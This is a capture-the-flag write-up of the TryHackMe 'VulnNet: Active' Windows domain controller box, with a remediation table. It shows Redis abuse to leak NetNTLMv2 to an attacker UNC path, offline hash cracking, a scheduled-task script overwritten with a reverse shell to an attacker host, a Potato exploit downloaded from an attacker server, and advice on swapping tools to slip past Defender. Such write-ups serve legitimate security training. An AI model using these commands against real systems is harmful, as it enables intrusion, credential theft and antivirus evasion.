# TryHackMe — VulnNet: Active

| | |
|---|---|
| **Platform** | TryHackMe |
| **Difficulty** | Medium |
| **OS** | Windows Server 2019 (Active Directory Domain Controller) |
| **Date** | 2026-12-12 |
| **Skills** | Thorough port scanning, unauthenticated Redis abuse, NetNTLMv2 capture & cracking, authenticated SMB re-enumeration, writable scheduled-task script → RCE, `SeImpersonatePrivilege` abuse, AV evasion by tool swap |

> Flags, passwords and hashes are redacted, following TryHackMe's write-up guidelines.

## Summary

My third **Active Directory** box, and the one that best taught me that **recon is not pattern-matching**. The DC is heavily firewalled — Kerberos (88), LDAP (389) and WinRM (5985) are all filtered, and the null session is locked down (no users, no shares). The whole box hinges on a service a fast scan had silently dropped: **Redis**.

1. A careful full scan reveals an unauthenticated **Redis** on 6379 that the first aggressive scan had missed.
2. Redis is open, empty and runs inside the profile of user **`enterprise-security`**. Pointing its working directory at a **UNC path** back to my machine and forcing a save makes it authenticate to my SMB listener → **NetNTLMv2 captured** and cracked.
3. With that credential, re-enumerating SMB exposes a writable share holding a **scheduled-task cleanup script**. Overwriting it with a reverse shell gives a shell as `enterprise-security` → **user flag**.
4. That account holds **`SeImpersonatePrivilege`**. Defender eats the usual `PrintSpoofer`, so I swap to **GodPotato** (different signature) → **SYSTEM** → **root flag**.

## 1. Reconnaissance — trust, but verify the scan

```bash
sudo nmap -p- --min-rate 1000 -T4 -oN ports.txt <TARGET>
```

The fast scan returns a DC-looking set — DNS, SMB/RPC, kpasswd (464), ADWS (9389) — but **no 88, no 389, no 5985**. Every usual AD entry point is filtered. Before concluding anything, I re-scanned **without** the aggressive rate (an over-driven scan rate-limits the host and silently drops ports):

```bash
sudo nmap -p- -T4 --max-retries 5 -oN ports_full.txt <TARGET>
```

```
6379/tcp  open  redis      ← this did not appear in the first scan
```

> **Lesson:** `--min-rate 1000 -T4` can mark a real service as `filtered`. When every visible door is locked, suspect your own scan first. The entire box was behind this one dropped port.

The service scan gave no domain name (no LDAP), so the null session fills that gap:

```bash
enum4linux-ng -A <TARGET>
# Domain: VULNNET / vulnnet.local   DC: VULNNET-BC3TCK1SHNQ
```

Both SAMR (`enumdomusers`) and LSA (`--rid-brute`) user enumeration return `ACCESS_DENIED`, and there are 0 shares. The anonymous session is a dead end — the way in is the odd service, Redis.

## 2. Unauthenticated Redis → NetNTLMv2 of `enterprise-security`

`redis-cli -h <TARGET>` connects with **no authentication** (Redis historically ships with none). Every database is empty (`INFO keyspace` is bare), so there is nothing to read. The value of an open Redis is what it can **write**:

```
redis> INFO server          # redis_version:2.8  os:Windows
redis> CONFIG GET dir        # C:\Users\enterprise-security\Downloads\Redis-x64-2.8.2402
```

Two takeaways: Redis **2.8** is old (pre-4.0 → no module-load RCE, and the 2025 Lua-sandbox CVEs do not apply — the exploit must match the version), and it runs inside **`enterprise-security`**'s profile.

> **Dead end avoided:** I first reached for a brand-new Redis RCE CVE. Wrong reflex — the CVE must fit the target's era, and more importantly an *open* Redis rarely needs an exploit at all. Try the front door first.

Instead of writing a file locally, point the save directory at a **UNC path** back to my host and force a save. A Windows service writing to `\\me\share` must **authenticate first**, leaking its NetNTLMv2:

```bash
sudo responder -I tun0          # fake SMB listener
```
```
redis> CONFIG SET dir \\<ATTACKER>\share
redis> CONFIG SET dbfilename x
redis> SAVE                      # errors out, but the auth already fired
```

Responder captures `enterprise-security`'s NetNTLMv2, cracked offline:

```bash
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt   # netntlmv2 (hashcat 5600)
# enterprise-security : <redacted>
```

## 3. Authenticated SMB → writable scheduled-task script → user

The lesson from every AD box: **re-enumerate the moment you hold a credential.** Shares that were invisible anonymously now appear:

```bash
nxc smb <TARGET> -u enterprise-security -p '<redacted>' --shares
#   Enterprise-Share   READ,WRITE      ← non-default, and writable
```

```bash
smbclient '//<TARGET>/Enterprise-Share' -U 'vulnnet.local/enterprise-security%<redacted>'
smb:\> ls      # PurgeIrrelevantData_1826.ps1
smb:\> get PurgeIrrelevantData_1826.ps1
```

```powershell
# PurgeIrrelevantData_1826.ps1
rm -Force C:\Users\Public\Documents\* -ErrorAction SilentlyContinue
```

A cleanup script in a share I can write to = a **scheduled task runs it on a timer**, as some other user. Overwrite it with a PowerShell reverse shell, upload it back, and catch the callback:

```bash
echo '<PowerShell TCP reverse shell to ATTACKER:4444>' > PurgeIrrelevantData_1826.ps1
smbclient '//<TARGET>/Enterprise-Share' -U 'vulnnet.local/enterprise-security%<redacted>' -c 'put PurgeIrrelevantData_1826.ps1'
nc -lvnp 4444      # task fires → shell as enterprise-security
```

```powershell
type C:\Users\enterprise-security\Desktop\user.txt   # <redacted>
```

## 4. Privilege escalation — SeImpersonate, past Defender

```powershell
whoami /priv
# SeImpersonatePrivilege   Enabled
```

`SeImpersonatePrivilege` is the classic road to SYSTEM via the "Potato" family: trick a SYSTEM service into authenticating to a named pipe you own, then impersonate its token. No backup/restore privileges are present, so this is the path.

The usual `PrintSpoofer64.exe` downloads fine over HTTP (confirmed by the `200` in the Python server log) but **vanishes from disk** — Windows Defender deletes it by signature. Rather than fight AV head-on, I swapped to a tool with a **different signature** that does the same job on Server 2019:

```powershell
iwr http://<ATTACKER>:8080/GodPotato.exe -OutFile C:\Windows\Temp\gp.exe   # survives Defender
C:\Windows\Temp\gp.exe -cmd "cmd /c whoami"                                 # NT AUTHORITY\SYSTEM
C:\Windows\Temp\gp.exe -cmd "cmd /c type C:\Users\Administrator\Desktop\system.txt"   # <redacted> → ROOT
```

## Attack chain

```
nmap (careful re-scan) → unexpected Redis 6379 on a locked-down DC
   → redis-cli (no auth), DBs empty, v2.8, runs as enterprise-security
   → CONFIG SET dir = \\attacker\share + SAVE → SMB auth to my Responder
   → NetNTLMv2 of enterprise-security → john → password
   → authenticated SMB re-enum → Enterprise-Share (WRITE)
   → PurgeIrrelevantData_1826.ps1 (scheduled task) → overwrite with reverse shell
   → shell as enterprise-security → USER FLAG
   → whoami /priv: SeImpersonatePrivilege
   → PrintSpoofer blocked by Defender → GodPotato → SYSTEM → ROOT FLAG
```

## Root causes and remediation

| Issue | Fix |
|---|---|
| Unauthenticated Redis exposed on a DC | Bind Redis to localhost, require auth, never run it on a DC |
| Redis able to write to arbitrary / UNC paths as a domain user | Run services as low-privileged accounts; egress-filter SMB outbound |
| Weak, crackable password on `enterprise-security` | Long random passwords |
| World-writable script executed by a scheduled task | Restrict write access to task scripts; least privilege |
| `SeImpersonatePrivilege` on a service account | Avoid granting it where not required |

## Lessons learned

- **A fast scan can hide the way in.** `--min-rate` / `-T4` against a rate-limiting host drops ports. When stuck, re-scan reliably before theorising — here, the whole box lived behind a single dropped port.
- **Match the exploit to the version/era.** A 2025 Redis CVE on a 2.8 box is a non-starter; and an open service usually needs no CVE at all.
- **Open Redis = a file-write primitive.** With no data to steal, point its directory at a UNC path and harvest the service account's NetNTLM.
- **Re-enumerate on every new credential.** The writable share only showed up once authenticated.
- **Writable script + scheduled task = RCE as the task's owner.** Same idea as a Linux cron-writable script, on Windows.
- **When AV eats a known tool, change the signature, don't give up.** `PrintSpoofer` → `GodPotato` did the same SeImpersonate abuse and slipped past Defender.
